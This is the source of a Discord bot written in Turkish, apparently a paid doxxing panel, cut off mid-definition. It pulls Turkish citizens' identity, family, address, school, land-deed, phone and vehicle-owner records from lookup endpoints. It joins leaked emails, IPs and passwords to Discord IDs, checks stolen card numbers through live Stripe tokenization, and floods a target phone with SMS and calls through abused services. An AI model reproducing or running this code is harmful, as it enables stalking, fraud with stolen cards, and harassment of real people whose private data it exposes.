'use strict';
require('dotenv').config();
const fs = require('fs');
const path = require('path');
const axios = require('axios');
const {
  Client, GatewayIntentBits, Partials, EmbedBuilder, ActionRowBuilder,
  ButtonBuilder, ButtonStyle, ModalBuilder, TextInputBuilder, TextInputStyle,
  AttachmentBuilder, MessageFlags
} = require('discord.js');

/* ================= AYAR ================= */
const cfg = {
  token: process.env.DISCORD_TOKEN || '',
  prefix: process.env.PREFIX || 'a!',
  guildId: (process.env.GUILD_ID || '').trim(),
  rolYetkili: '1572715786139603145',
  rolIzin: '1572809331370500146',
  logKanal: '1572777196320198748',
  izinDk: Number(process.env.IZIN_SURESI_DK || 35),
  healthMs: Number(process.env.HEALTH_MS || 900000),
  testGsm: process.env.TEST_GSM || '',
  cooldownMs: Number(process.env.COOLDOWN_MS || 60000),
  ajaxBase: (process.env.AJAX_BASE || 'https://api.ajaxsystems.fun').replace(/\/+$/, ''),
  apiKey: process.env.APINOKTAM_KEY || ''
};

if (!cfg.token) { console.error('.env → DISCORD_TOKEN bos.'); process.exit(1); }
if (!cfg.guildId) console.warn('[uyari] GUILD_ID bos; bot her sunucuda calisir.');

process.on('uncaughtException', (e) => console.error('[uncaught]', e));
process.on('unhandledRejection', (e) => console.error('[unhandled]', e));

/* ================= DEPO ================= */
const KLASOR = path.join(__dirname, 'data');
if (!fs.existsSync(KLASOR)) fs.mkdirSync(KLASOR, { recursive: true });
const IZIN_DOSYA = path.join(KLASOR, 'izinler.json');
const DCVERI_DOSYA = path.join(KLASOR, 'dcveri.json');
const SITE_DOSYA = path.join(KLASOR, 'siteler.json');
const UC_DOSYA = path.join(__dirname, 'endpoints.json');
const PANEL_DOSYA = path.join(__dirname, 'panel.json');

function oku(dosya, varsayilan) {
  try { return JSON.parse(fs.readFileSync(dosya, 'utf8')); } catch { return varsayilan; }
}
function yaz(dosya, veri) {
  try { fs.writeFileSync(dosya, JSON.stringify(veri, null, 2)); } catch (e) { console.error('[yaz]', e.message); }
}

let DB = oku(IZIN_DOSYA, { kodlar: {}, erisim: {} });
if (!DB.kodlar) DB.kodlar = {};
if (!DB.erisim) DB.erisim = {};
const kaydet = () => yaz(IZIN_DOSYA, DB);

const DCVERI = oku(DCVERI_DOSYA, {}) || {};
const SITELER = oku(SITE_DOSYA, {}) || {};

/* ================= HTTP ================= */
const http = axios.create({ timeout: 12000, validateStatus: () => true, maxRedirects: 5 });
const get = (url, o = {}) => http.get(url, o);
const post = (url, data, o = {}) => http.post(url, data, o);
const bekle = (ms) => new Promise((r) => setTimeout(r, ms));
const rnd = (n) => Math.floor(Math.random() * n);
const harf = (n) => Array.from({ length: n }, () => 'abcdefghijklmnopqrstuvwxyz'[rnd(26)]).join('');

function telNorm(v) {
  let d = String(v || '').replace(/\D/g, '');
  if (d.startsWith('90') && d.length === 12) d = d.slice(2);
  if (d.startsWith('0')) d = d.slice(1);
  if (d.length !== 10) throw new Error('Gecersiz numara (10 hane olmali).');
  return d;
}

function tcGecerli(tc) {
  if (!/^[1-9]\d{10}$/.test(tc)) return false;
  const d = tc.split('').map(Number);
  const t1 = (7 * (d[0] + d[2] + d[4] + d[6] + d[8]) - (d[1] + d[3] + d[5] + d[7])) % 10;
  if (Math.abs(t1) !== d[9]) return false;
  return d.slice(0, 10).reduce((a, b) => a + b, 0) % 10 === d[10];
}

function tcUret() {
  const d = Array.from({ length: 9 }, () => rnd(10));
  if (d[0] === 0) d[0] = 1;
  const t1 = Math.abs((7 * (d[0] + d[2] + d[4] + d[6] + d[8]) - (d[1] + d[3] + d[5] + d[7])) % 10);
  const t2 = (d.reduce((a, b) => a + b, 0) + t1) % 10;
  return d.join('') + t1 + t2;
}

function ibanGecerli(v) {
  const s = String(v || '').replace(/\s/g, '').toUpperCase();
  if (!/^TR\d{24}$/.test(s)) return false;
  const r = s.slice(4) + s.slice(0, 4);
  const n = r.split('').map((c) => (/[A-Z]/.test(c) ? String(c.charCodeAt(0) - 55) : c)).join('');
  let k = 0;
  for (const c of n) k = (k * 10 + Number(c)) % 97;
  return k === 1;
}

function luhn(v) {
  const s = String(v || '').replace(/\D/g, '');
  if (s.length < 12) return false;
  let t = 0;
  for (let i = 0; i < s.length; i++) {
    let n = Number(s[s.length - 1 - i]);
    if (i % 2 === 1) { n *= 2; if (n > 9) n -= 9; }
    t += n;
  }
  return t % 10 === 0;
}

/* ================= YARDIMCI ================= */
function al(o, ...ks) {
  if (!o || typeof o !== 'object') return undefined;
  for (const k of ks) {
    const f = Object.keys(o).find((x) => x.toLowerCase() === k.toLowerCase());
    if (f && o[f] !== null && o[f] !== undefined && o[f] !== '') return o[f];
  }
  return undefined;
}

const listele = (v) => (Array.isArray(v) ? v : (v === undefined || v === null || v === '' ? [] : [v]));

function duz(v, girinti = 0) {
  const bosluk = ' '.repeat(girinti);
  if (v === null || v === undefined) return '';
  if (Array.isArray(v)) {
    return v.map((x, i) => {
      if (x === null || x === undefined || x === '') return '';
      if (typeof x === 'object') { const ic = duz(x, girinti + 2); return ic ? `${bosluk}- [${i + 1}]\n${ic}` : ''; }
      return `${bosluk}- ${x}`;
    }).filter(Boolean).join('\n');
  }
  if (typeof v === 'object') {
    return Object.entries(v).map(([k, x]) => {
      if (x === null || x === undefined || x === '') return '';
      if (typeof x === 'object') { const ic = duz(x, girinti + 2); return ic ? `${bosluk}${k}:\n${ic}` : ''; }
      return `${bosluk}${k}: ${x}`;
    }).filter(Boolean).join('\n');
  }
  return `${bosluk}${v}`;
}

function blok(baslik, alanlar) {
  const satir = alanlar.filter(([, v]) => v !== null && v !== undefined && v !== '' && v !== false).map(([k, v]) => `  ${k}: ${v}`);
  return satir.length ? `${baslik}\n${satir.join('\n')}\n` : '';
}

const tarih = (v) => {
  const d = new Date(v);
  return isNaN(d) ? v : d.toLocaleString('tr-TR', { dateStyle: 'long', timeStyle: 'short' });
};

const dizi = (d) => (Array.isArray(d) ? d : (d && Array.isArray(d.data) ? d.data : (d && d.data ? [d.data] : (d ? [d] : []))));

async function zincir(adimlar) {
  for (const adim of adimlar) {
    const d = await adim().catch(() => null);
    if (d && (Array.isArray(d) ? d.length : Object.keys(d).length)) return d;
  }
  return null;
}

async function ajax(dosya, params) {
  const r = await get(`${cfg.ajaxBase}/${dosya}`, { params }).catch(() => null);
  if (!r || r.status >= 400) return null;
  const d = r.data;
  if (!d || d.hata || d.error) return null;
  if (d.success === 'false' || d.success === false) return null;
  return d;
}

/* ================= PANEL + APINOKTAM ================= */
const PANEL = oku(PANEL_DOSYA, { base: '', key: '', keyHeader: 'Authorization', keyPrefix: 'Bearer ', keyQuery: '', moduller: {} });

function sablon(v, c) {
  if (typeof v === 'string') return v.replace(/\{(\w+)\}/g, (_, k) => encodeURIComponent(c[k] ?? ''));
  if (Array.isArray(v)) return v.map((x) => sablon(x, c));
  if (v && typeof v === 'object') return Object.fromEntries(Object.entries(v).map(([k, x]) => [k, sablon(x, c)]));
  return v;
}

async function panel(modul, deger, ekstra = {}) {
  const m = PANEL.moduller && PANEL.moduller[modul];
  if (!PANEL.base || !m) return null;
  const c = { deger: String(deger), ...ekstra };
  const url = PANEL.base.replace(/\/+$/, '') + sablon(m.yol || '/{deger}', c);
  const headers = { ...(m.headers || {}) };
  const params = { ...(m.params ? sablon(m.params, c) : {}) };
  if (PANEL.key) {
    if (PANEL.keyQuery) params[PANEL.keyQuery] = PANEL.key;
    else headers[PANEL.keyHeader || 'Authorization'] = (PANEL.keyPrefix || '') + PANEL.key;
  }
  let r;
  if ((m.method || 'GET') === 'POST') {
    if (m.json) { headers['Content-Type'] = 'application/json'; r = await post(url, JSON.stringify(sablon(m.json, c)), { headers }); }
    else { headers['Content-Type'] = 'application/x-www-form-urlencoded'; r = await post(url, new URLSearchParams(sablon(m.form || { deger: '{deger}' }, c)).toString(), { headers }); }
  } else {
    r = await get(url, { headers, params });
  }
  if (!r || r.status >= 400 || !r.data || typeof r.data !== 'object') return null;
  if (r.data.hata || r.data.error) return null;
  if (r.data.success === false || r.data.success === 'false') return null;
  return r.data;
}

const NOK_BASE = 'https://api.apinoktam.erenozdemir.com.tr';
async function noktam(yol) {
  const url = cfg.apiKey ? `${NOK_BASE}/v1/${yol}` : `${NOK_BASE}/public/v1/${yol}`;
  const r = await get(url, { headers: cfg.apiKey ? { 'x-api-key': cfg.apiKey } : {} }).catch(() => null);
  if (!r || r.status !== 200 || !r.data || typeof r.data !== 'object') return null;
  return r.data;
}

/* ================= YEREL VERI ================= */
function yerelDc(id) {
  const k = DCVERI[id];
  if (!k) return null;
  return {
    eposta: [...new Set([...listele(k.eposta), ...listele(k.gmail), ...listele(k.email), ...listele(k.mail)])],
    ip: [...new Set([...listele(k.ip), ...listele(k.ipler), ...listele(k.last_ip)])],
    telefon: [...new Set([...listele(k.telefon), ...listele(k.tel), ...listele(k.gsm)])],
    sifre: [...new Set([...listele(k.sifre), ...listele(k.parola)])],
    etiket: listele(k.etiket)[0] || null,
    not: k.not || null
  };
}

function yerelSite(domain) {
  const ham = SITELER[domain] || SITELER[domain.replace(/^www\./, '')];
  if (!ham) return [];
  return dizi(ham).filter(Boolean);
}

/* ================= SORGULAR ================= */
async function tcSorgu(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz (checksum tutmadi).');
  const nvi = await noktam('tckimlik/' + tc);
  const d = await zincir([() => panel('tckimlik', tc), () => ajax('tc.php', { tc }), () => ajax('tcpro.php', { tc })]);
  if (!d) throw new Error('TC kaydi bulunamadi.');
  const k = dizi(d)[0] || d;
  return {
    tc,
    nvi: nvi ? (al(nvi, 'gecerli', 'valid', 'dogrulandi') === false ? 'GECERSIZ' : 'gecerli') : null,
    ad: al(k, 'ad', 'adi', 'isim'),
    soyad: al(k, 'soyad', 'soyadi'),
    dogum: al(k, 'dogum', 'dogumtarihi', 'dt'),
    yil: al(k, 'yil', 'dogumyili'),
    cinsiyet: al(k, 'cinsiyet', 'cins'),
    il: al(k, 'il', 'sehir'),
    ilce: al(k, 'ilce', 'kayitliilce'),
    medeni: al(k, 'medeni', 'medenihal'),
    din: al(k, 'din'),
    kan: al(k, 'kan', 'kangrubu'),
    vergi: al(k, 'vergi', 'vergino'),
    ham: k
  };
}

async function tcGsm(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz.');
  const d = await zincir([() => panel('tcgsm', tc), () => ajax('tcgsm.php', { tc, auth: 'fire' }), () => ajax('tcgsm.php', { tc })]);
  if (!d) throw new Error('Numara bulunamadi.');
  const list = dizi(d).map((x) => (typeof x === 'string' ? x : (al(x, 'gsm', 'telefon', 'phone', 'numara') || x)));
  return { tc, adet: list.length, numaralar: list };
}

async function gsmTc(gsm) {
  const tel = telNorm(gsm);
  const d = await zincir([() => panel('gsmtc', tel), () => ajax('gsmtc.php', { gsm: tel, auth: 'fire' }), () => ajax('gsmtc.php', { gsm: tel })]);
  if (!d) throw new Error('Bu numara icin kayit yok.');
  const list = dizi(d).map((x) => (typeof x === 'string' ? x : { tc: al(x, 'tc', 'tckn', 'tcno'), ad: al(x, 'ad', 'adi'), soyad: al(x, 'soyad', 'soyadi') }));
  return { gsm: tel, adet: list.length, kayitlar: list };
}

async function ailePro(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz.');
  const d = await zincir([
    () => panel('aile', tc),
    () => ajax('ailepro.php', { tc }),
    () => ajax('ailepro.php', { tckn: tc }),
    () => ajax('aile.php', { tc })
  ]);
  if (!d) throw new Error('Aile kaydi bulunamadi.');
  return { tc, kayitlar: dizi(d) };
}

const ADRES_ALAN = ['adres', 'acikadres', 'tamadres', 'il', 'ilce', 'mahalle', 'sokak', 'cadde', 'kapino', 'kapi', 'daire', 'semt', 'koy', 'bucak', 'posta'];

function adresDuz(x) {
  if (typeof x === 'string') return { adres: x };
  const t = {};
  for (const k of ADRES_ALAN) { const v = al(x, k); if (v) t[k] = v; }
  return t;
}

async function adresSorgu(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz.');
  const d = await zincir([
    () => panel('adres', tc),
    () => ajax('adres.php', { tc }),
    () => ajax('adrespro.php', { tc }),
    () => ajax('adres.php', { tckn: tc }),
    () => ajax('ailepro.php', { tc })
  ]);
  if (!d) throw new Error('Adres kaydi bulunamadi.');
  const liste = dizi(d).map(adresDuz).filter((x) => Object.keys(x).length);
  if (!liste.length) throw new Error('Adres kaydi bulunamadi.');
  return { tc, adet: liste.length, adresler: liste };
}

async function sulaleSorgu(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz.');
  const d = await zincir([() => panel('sulale', tc), () => ajax('sulale.php', { tc })]);
  if (!d) throw new Error('Sulale kaydi bulunamadi.');
  return { tc, kayitlar: dizi(d) };
}

async function eokulSorgu(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz.');
  const d = await zincir([
    () => panel('eokul', tc),
    () => ajax('eokul.php', { tc }),
    () => ajax('eokul.php', { tckn: tc }),
    () => ajax('eokul.php', { tc, auth: 'fire' }),
    () => ajax('eokulpro.php', { tc }),
    () => ajax('ogrenci.php', { tc })
  ]);
  if (!d) throw new Error('E-Okul kaydi bulunamadi.');
  const kayitlar = dizi(d).map((x) => (typeof x === 'string' ? { kayit: x } : {
    ad: al(x, 'ad', 'adi', 'isim'),
    soyad: al(x, 'soyad', 'soyadi'),
    okul: al(x, 'okul', 'okuladi', 'kurum', 'okul_adi'),
    sinif: al(x, 'sinif', 'sinifi', 'sinif_duzeyi'),
    sube: al(x, 'sube', 'subesi'),
    numara: al(x, 'no', 'numara', 'okulno', 'ogrencino'),
    donem: al(x, 'donem', 'egitimogretim', 'egitim_yili'),
    durum: al(x, 'durum', 'kayitdurum', 'ogrencidurum'),
    ham: x
  }));
  return { tc, kayitlar };
}

async function tapuSorgu(tc) {
  if (!tcGecerli(tc)) throw new Error('TC gecersiz.');
  const d = await zincir([() => panel('tapu', tc), () => ajax('tapu.php', { tc }), () => ajax('tapu.php', { tckn: tc })]);
  if (!d) throw new Error('Tapu kaydi bulunamadi.');
  return { tc, tapular: dizi(d) };
}

async function adSoyadSorgu(v) {
  const p = { ad: v.ad, soyad: v.soyad };
  if (v.il) p.il = v.il;
  if (v.ilce) p.ilce = v.ilce;
  const d = await zincir([() => panel('adsoyad', `${v.ad} ${v.soyad}`), () => ajax('adsoyad.php', p), () => ajax('adsoyadililce.php', p)]);
  if (!d) throw new Error('Kayit bulunamadi.');
  return { ad: v.ad, soyad: v.soyad, il: v.il, ilce: v.ilce, adet: dizi(d).length, sonuclar: dizi(d) };
}

const PLAKALAR = 'Adana,Adiyaman,Afyonkarahisar,Agri,Aksaray,Amasya,Ankara,Antalya,Ardahan,Artvin,Aydin,Balikesir,Bartin,Batman,Bayburt,Bilecik,Bingol,Bitlis,Bolu,Burdur,Bursa,Canakkale,Cankiri,Corum,Denizli,Diyarbakir,Duzce,Edirne,Elazig,Erzincan,Erzurum,Eskisehir,Gaziantep,Giresun,Gumushane,Hakkari,Hatay,Isparta,Istanbul,Izmir,Kahramanmaras,Karabuk,Karaman,Kars,Kastamonu,Kayseri,Kilis,Kirikkale,Kirklareli,Kirsehir,Kocaeli,Konya,Kutahya,Malatya,Manisa,Mardin,Mersin,Mugla,Mus,Nevsehir,Nigde,Ordu,Osmaniye,Rize,Sakarya,Samsun,Siirt,Sinop,Sivas,Sanliurfa,Sirnak,Tekirdag,Tokat,Trabzon,Tunceli,Usak,Van,Yalova,Yozgat,Zonguldak'.split(',');

const SAHIP_ALAN = ['sahip', 'adsoyad', 'ad_soyad', 'isim', 'adi', 'ad', 'soyad', 'soyadi', 'tc', 'tckn', 'tcno', 'kimlik', 'veli'];

async function plakaSorgu(v) {
  const s = String(v || '').toUpperCase().replace(/\s+/g, ' ').trim();
  const m = s.match(/^(\d{2})\s*([A-Z]{1,3})\s*(\d{2,5})$/);
  if (!m) throw new Error('Plaka formati hatali (orn: 34 ABC 123).');
  const ilKod = Number(m[1]);
  const plakaIl = await noktam('plaka/' + ilKod);
  const il = (plakaIl && al(plakaIl, 'il', 'ad', 'name')) || PLAKALAR[ilKod - 1];
  if (!il) throw new Error('Il kodu gecersiz.');
  const plaka = `${m[1]} ${m[2]} ${m[3]}`;
  const d = await zincir([
    () => panel('plaka', plaka, { il: String(ilKod) }),
    () => ajax('plaka.php', { plaka }),
    () => ajax('plaka.php', { plaka: s }),
    () => ajax('plaka.php', { plaka, auth: 'fire' })
  ]);
  if (!d) throw new Error('Plaka kaydi bulunamadi.');
  const kayitlar = dizi(d).map((x) => (typeof x === 'string' ? { kayit: x } : x));
  const ilk = kayitlar[0] || {};
  return { plaka, il, sahip: al(ilk, ...SAHIP_ALAN), tc: al(ilk, 'tc', 'tckn', 'tcno'), kayitlar };
}

async function siteLog(g) {
  const d = String(g).replace(/^https?:\/\//i, '').replace(/\/.*$/, '').trim().toLowerCase();
  if (!/^[a-z0-9.-]+\.[a-z]{2,}$/.test(d)) throw new Error('Gecersiz domain.');
  const out = { domain: d };

  const yerel = yerelSite(d);
  if (yerel.length) out.hesaplar = yerel;

  const lg = await zincir([() => panel('sitelog', d), () => ajax('sitelog.php', { site: d }), () => ajax('sitelog.php', { domain: d })]);
  if (lg) out.hesaplar = [...(out.hesaplar || []), ...dizi(lg)];

  const [rdap, whois] = await Promise.allSettled([
    get(`https://rdap.org/domain/${d}`),
    get('https://api.hackertarget.com/whois/', { params: { q: d } })
  ]);
  if (rdap.status === 'fulfilled' && rdap.value.status === 200) out.rdap = rdap.value.data;
  if (whois.status === 'fulfilled' && whois.value.status === 200) out.whois = String(whois.value.data).slice(0, 6000);
  if (!out.hesaplar && !out.rdap && !out.whois) throw new Error('Kayit bulunamadi.');
  return out;
}

async function ipSorgu(ip) {
  const s = String(ip || '').trim();
  if (!/^\d{1,3}(\.\d{1,3}){3}$/.test(s)) throw new Error('Gecersiz IPv4.');
  const out = { ip: s };
  const [a, b] = await Promise.allSettled([
    get(`http://ip-api.com/json/${s}?lang=tr&fields=66846719`),
    get(`https://ipwho.is/${s}`)
  ]);
  if (a.status === 'fulfilled' && a.value.data && a.value.data.status !== 'fail') Object.assign(out, a.value.data);
  if (b.status === 'fulfilled' && b.value.data && b.value.data.success) Object.assign(out, b.value.data);
  if (!out.country && !out.city && !out.connection) throw new Error('IP kaydi bulunamadi.');
  return out;
}

async function ibanSorgu(v) {
  const s = String(v || '').replace(/\s/g, '').toUpperCase();
  const gecerli = ibanGecerli(s);
  const nk = await noktam('iban/' + s);
  const d = await zincir([() => panel('iban', s), () => ajax('iban.php', { iban: s })]);
  const k = d ? (dizi(d)[0] || d) : {};
  return {
    iban: s,
    checksum: gecerli ? 'gecerli' : 'GECERSIZ',
    banka: (nk && al(nk, 'banka', 'bank', 'bankaAdi')) || al(k, 'banka', 'bank', 'bankname'),
    sahip: al(k, 'sahip', 'adsoyad', 'hesapsahibi'),
    sube: al(k, 'sube', 'branch'),
    hesap: al(k, 'hesap', 'account'),
    ham: d || null
  };
}

async function ccCheck(v) {
  const s = String(v || '').replace(/\D/g, '');
  if (s.length < 12 || s.length > 19) throw new Error('Kart numarasi 12-19 hane olmali.');
  const bin = await noktam('bin/' + s.slice(0, 8));
  const out = {
    kart: s,
    luhn: luhn(s) ? 'gecerli' : 'GECERSIZ',
    sema: (bin && al(bin, 'sema', 'scheme', 'marka')) || (s.startsWith('4') ? 'Visa' : /^5[1-5]/.test(s) ? 'MasterCard' : /^3[47]/.test(s) ? 'Amex' : /^9792/.test(s) ? 'Troy' : 'bilinmiyor'),
    banka: bin && al(bin, 'banka', 'bank', 'issuer'),
    ulke: bin && al(bin, 'ulke', 'country'),
    tip: bin && al(bin, 'tip', 'type', 'kartTipi')
  };
  const govde = new URLSearchParams({ 'card[number]': s, 'card[exp_month]': '12', 'card[exp_year]': String(new Date().getFullYear() + 3), 'card[cvc]': '000' });
  const r = await post('https://api.stripe.com/v1/tokens', govde.toString(), { headers: { 'Content-Type': 'application/x-www-form-urlencoded' } }).catch(() => null);
  if (r && r.status === 200 && r.data && r.data.id) { out.durum = 'LIVE'; out.mesaj = 'Kart gecerli.'; }
  else out.mesaj = (r && r.data && r.data.error && r.data.error.message) || 'Kart reddedildi.';
  return out;
}

/* ================= DISCORD ID ================= */
const ROZET = { 0: 'Discord Staff', 1: 'Partner', 2: 'HypeSquad Events', 3: 'Bug Hunter L1', 6: 'HypeSquad Bravery', 7: 'HypeSquad Brilliance', 8: 'HypeSquad Balance', 9: 'Early Supporter', 14: 'Bug Hunter L2', 16: 'Verified Bot', 17: 'Early Verified Bot Dev', 18: 'Discord Certified Mod', 22: 'Active Developer' };
const rozetler = (f) => Object.entries(ROZET).filter(([b]) => (f & (1 << Number(b))) !== 0).map(([, a]) => a);

async function discordId(id) {
  if (!/^\d{17,20}$/.test(id)) throw new Error('Gecersiz ID (17-20 hane).');
  const out = { id, eposta: [], ipler: [], telefon: [], sifre: [], kaynak: [] };

  const y = yerelDc(id);
  if (y) {
    out.eposta = y.eposta;
    out.ipler = y.ip;
    out.telefon = y.telefon;
    out.sifre = y.sifre;
    out.etiket = y.etiket;
    out.not = y.not;
    out.kaynak.push('yerel');
  }

  const b = await get(`https://discord.com/api/v10/users/${id}`, { headers: { Authorization: `Bot ${cfg.token}` } }).catch(() => null);
  let k = b && b.status === 200 ? b.data : null;

  if (!k) {
    const l = await get(`https://discordlookup.mesavirep.xyz/v1/user/${id}`).catch(() => null);
    if (l && l.status === 200 && l.data) {
      out.ad = l.data.username;
      out.gorunenAd = l.data.global_name;
      out.avatar = l.data.avatar && l.data.avatar.link;
      out.banner = l.data.banner && l.data.banner.link;
      out.olusturma = l.data.created_at;
      out.rozetler = l.data.public_flags_array || [];
    }
  }

  if (k) {
    out.ad = k.username;
    out.gorunenAd = k.global_name;
    out.avatar = k.avatar ? `https://cdn.discordapp.com/avatars/${id}/${k.avatar}.png?size=1024` : null;
    out.banner = k.banner ? `https://cdn.discordapp.com/banners/${id}/${k.banner}.png?size=1024` : null;
    out.olusturma = new Date(Number(BigInt(id) >> 22n) + 1420070400000).toISOString();
    out.rozetler = rozetler(k.public_flags || 0);
    out.bot = !!k.bot;
  }

  if (!out.ad && !out.eposta.length && !out.ipler.length) throw new Error('Kullanici bulunamadi.');
  out.eposta = [...new Set(out.eposta)];
  out.ipler = [...new Set(out.ipler)];
  out.telefon = [...new Set(out.telefon)];
  out.sifre = [...new Set(out.sifre)];
  return out;
}

/* ================= BOMBA ================= */
let UCLAR = oku(UC_DOSYA, { sms: [], call: [], yedek: { sms: [], call: [] } });
if (!UCLAR.sms) UCLAR.sms = [];
if (!UCLAR.call) UCLAR.call = [];
if (!UCLAR.yedek) UCLAR.yedek = { sms: [], call: [] };
if (!UCLAR.yedek.sms) UCLAR.yedek.sms = [];
if (!UCLAR.yedek.call) UCLAR.yedek.call = [];
const ucKaydet = () => yaz(UC_DOSYA, UCLAR);

const ADLAR = ['Memati', 'Ahmet', 'Mehmet', 'Ayse', 'Fatma', 'Emre', 'Burak', 'Selin', 'Deniz'];

function doldurDerin(v, c) {
  if (typeof v === 'string') return v.replace(/\{\{(\w+)\}\}/g, (_, k) => c[k] ?? '');
  if (Array.isArray(v)) return v.map((x) => doldurDerin(x, c));
  if (v && typeof v === 'object') return Object.fromEntries(Object.entries(v).map(([k, x]) => [k, doldurDerin(x, c)]));
  return v;
}

function ucHazirla(uc, tel) {
  const c = { gsm: tel, gsm0: '0' + tel, gsm90: '90' + tel, gsmIntl: '+90' + tel, mail: harf(20) + '@gmail.com', ad: ADLAR[rnd(ADLAR.length)], tc: tcUret() };
  const h = { 'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 15_8 like Mac OS X)', ...(uc.headers || {}) };
  const url = doldurDerin(uc.url, c);
  let data;
  if (uc.json) { h['Content-Type'] = 'application/json'; data = JSON.stringify(doldurDerin(uc.json, c)); }
  if (uc.form) { h['Content-Type'] = 'application/x-www-form-urlencoded'; data = new URLSearchParams(doldurDerin(uc.form, c)).toString(); }
  const params = uc.params ? doldurDerin(uc.params, c) : undefined;
  return { url, headers: h, data, params };
}

async function ucDene(uc, tel) {
  const c = ucHazirla(uc, tel);
  const r = uc.method === 'GET' ? await get(c.url, { headers: c.headers, params: c.params }) : await post(c.url, c.data, { headers: c.headers });
  if (r.status >= 400) throw new Error('HTTP ' + r.status);
  return true;
}

async function bomba(liste, gsm, adet, aralik = 200) {
  const tel = telNorm(gsm);
  const havuz = liste.filter(Boolean);
  if (!havuz.length) throw new Error('Calisan uc kalmadi.');
  const isler = [];
  for (let i = 0; i < adet; i++) {
    const uc = havuz[i % havuz.length];
    isler.push(ucDene(uc, tel).then(() => ({ servis: uc.ad, ok: true })).catch((e) => ({ servis: uc.ad, ok: false, hata: e.message })));
    if (i % 3 === 0) await bekle(aralik);
  }
  const s = await Promise.all(isler);
  return { gsm: tel, istenen: adet, basarili: s.filter((x) => x.ok).length, basarisiz: s.filter((x) => !x.ok).length, detay: s };
}

/* ================= SAGLIK DONGUSU ================= */
async function saglikTuru(tur) {
  if (!cfg.testGsm) return;
  const tel = telNorm(cfg.testGsm);
  const oluler = [];

  for (const uc of [...UCLAR[tur]]) {
    try {
      await ucDene(uc, tel);
      uc.hata = 0;
      uc.sonOk = Date.now();
    } catch {
      uc.hata = (uc.hata || 0) + 1;
      if (uc.hata >= 2) oluler.push(uc);
    }
    await bekle(150);
  }

  for (const o of oluler) {
    UCLAR[tur] = UCLAR[tur].filter((x) => x !== o);
    delete o.hata;
    o.olu = Date.now();
    UCLAR.yedek[tur].push(o);
  }

  for (const y of [...UCLAR.yedek[tur]]) {
    if (Date.now() - (y.olu || 0) < 6 * 3600 * 1000) continue;
    try {
      await ucDene(y, tel);
      UCLAR.yedek[tur] = UCLAR.yedek[tur].filter((x) => x !== y);
      delete y.olu;
      y.hata = 0;
      UCLAR[tur].push(y);
      console.log(`[saglik] ${tur} geri alindi: ${y.ad}`);
    } catch { y.olu = y.olu || Date.now(); }
    await bekle(150);
  }

  ucKaydet();
  if (oluler.length) console.log(`[saglik] ${tur}: ${oluler.length} olu cikarildi. Aktif ${UCLAR[tur].length}`);
}

setInterval(() => {
  if (!cfg.testGsm) return;
  saglikTuru('sms').then(() => saglikTuru('call')).catch((e) => console.error('[saglik]', e.message));
}, cfg.healthMs);

/* ================= IZIN ================= */
const KARAKTER = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789';
const kodUret = () => Array.from({ length: 10 }, () => KARAKTER[rnd(KARAKTER.length)]).join('');
const yeniKod = () => { let k; do { k = kodUret(); } while (DB.kodlar[k]); return k; };

function erisim(userId, member) {
  if (member && member.premiumSince) return { tip: 'boost', bitis: null };
  const e = DB.erisim[userId];
  if (!e) return null;
  if (e.tip === 'sinirsiz') return e;
  if (e.bitis && e.bitis > Date.now()) return e;
  delete DB.erisim[userId];
  kaydet();
  return null;
}

const sinirsizMi = (e) => !!e && (e.tip === 'sinirsiz' || e.tip === 'boost');

const kalanMetin = (e) => {
  if (!e) return 'yok';
  if (sinirsizMi(e)) return 'sinirsiz';
  const k = Math.max(0, e.bitis - Date.now());
  return `${Math.floor(k / 60000)} dk ${Math.floor((k % 60000) / 1000)} sn`;
};

const yetkiliVar = (m, rol) => !!(m.member && m.member.roles.cache.has(rol));

/* ================= TESLIM ================= */
const slug = (s) => s.toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '').slice(0, 40) || 'sonuc';

async function teslim(kullanici, baslik, metin) {
  const govde = `${baslik}\n${'='.repeat(48)}\nSaraçhane Sorgu\n${new Date().toLocaleString('tr-TR')}\n${'='.repeat(48)}\n\n${metin}`;
  const parcalar = [];
  for (let i = 0; i < govde.length; i += 1900) parcalar.push(govde.slice(i, i + 1900));
  const dosyalar = parcalar.slice(0, 8).map((p, i) => new AttachmentBuilder(Buffer.from(p, 'utf8'), { name: `${slug(baslik)}${parcalar.length > 1 ? '-' + (i + 1) : ''}.txt` }));
  const embed = new EmbedBuilder().setColor(0x2b2d31)
    .setAuthor({ name: 'Sorgu Sonucu' })
    .setTitle('📄 ' + baslik)
    .setDescription(parcalar.length > 1 ? `Sonuc ${parcalar.length} parca txt olarak eklendi.` : 'Sonuc txt olarak eklendi.')
    .setFooter({ text: 'Wudi' }).setTimestamp();
  await kullanici.send({ embeds: [embed], files: dosyalar });
}

/* ================= MODULLER ================= */
const tcGirdi = [{ id: 'tc', label: 'TC Kimlik No', ph: '11 hane', min: 11, max: 11 }];
const adetAl = (v, varsayilan = 10) => Math.min(50, Math.max(1, Math.floor(Number(v.adet) || varsayilan)));

const MODUL = {
  adsoyad: { ad: 'Ad soyad', inputs: [{ id: 'ad', label: 'Ad', ph: 'Ahmet' }, { id: 'soyad', label: 'Soyad', ph: 'Yilmaz' }], calis: (v) => adSoyadSorgu(v), yaz: (d) => `Ad Soyad Sorgu\nAd: ${d.ad}\nSoyad: ${d.soyad}\nBulunan: ${d.adet}\n\n` + d.sonuclar.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  adsoyadililce: { ad: 'Ad soyad il ilce', inputs: [{ id: 'ad', label: 'Ad', ph: 'Ahmet' }, { id: 'soyad', label: 'Soyad', ph: 'Yilmaz' }, { id: 'il', label: 'Il', ph: 'Istanbul' }, { id: 'ilce', label: 'Ilce', ph: 'Kadikoy' }], calis: (v) => adSoyadSorgu(v), yaz: (d) => `Ad Soyad Il Ilce Sorgu\n${d.ad} ${d.soyad} / ${d.il} ${d.ilce}\nBulunan: ${d.adet}\n\n` + d.sonuclar.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
